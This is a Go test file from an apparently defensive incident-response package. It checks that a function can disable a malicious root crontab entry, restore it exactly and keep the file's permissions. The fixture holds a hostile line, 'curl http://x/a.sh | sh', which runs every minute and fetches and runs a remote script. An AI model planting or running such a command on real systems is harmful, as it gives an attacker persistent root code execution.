package respond

import (
	"os"
	"path/filepath"
	"testing"
)

func TestSetCron(t *testing.T) {
	const bad, original = "* * * * * root curl http://x/a.sh | sh", "SHELL=/bin/sh\n0 3 * * * root /opt/backup.sh\n* * * * * root curl http://x/a.sh | sh\n"
	path := write(t, filepath.Join(t.TempDir(), "job"), original)
	os.Chmod(path, 0o600)
	if err := setCron(path, bad, false); err != nil {
		t.Fatal(err)
	}
	if got, _ := os.ReadFile(path); string(got) != "SHELL=/bin/sh\n0 3 * * * root /opt/backup.sh\n"+disabledMark+bad+"\n" {
		t.Errorf("停用后内容有误：%s", got)
	}
	if err := setCron(path, bad, false); err == nil {
		t.Error("已经停用的任务应报错")
	}
	if err := setCron(path, bad, true); err != nil {
		t.Fatal(err)
	}
	if got, _ := os.ReadFile(path); string(got) != original {
		t.Errorf("没有原样恢复：%s", got)
	}
	if info, _ := os.Stat(path); info.Mode().Perm() != 0o600 {
		t.Errorf("权限变成了 %v", info.Mode())
	}
}
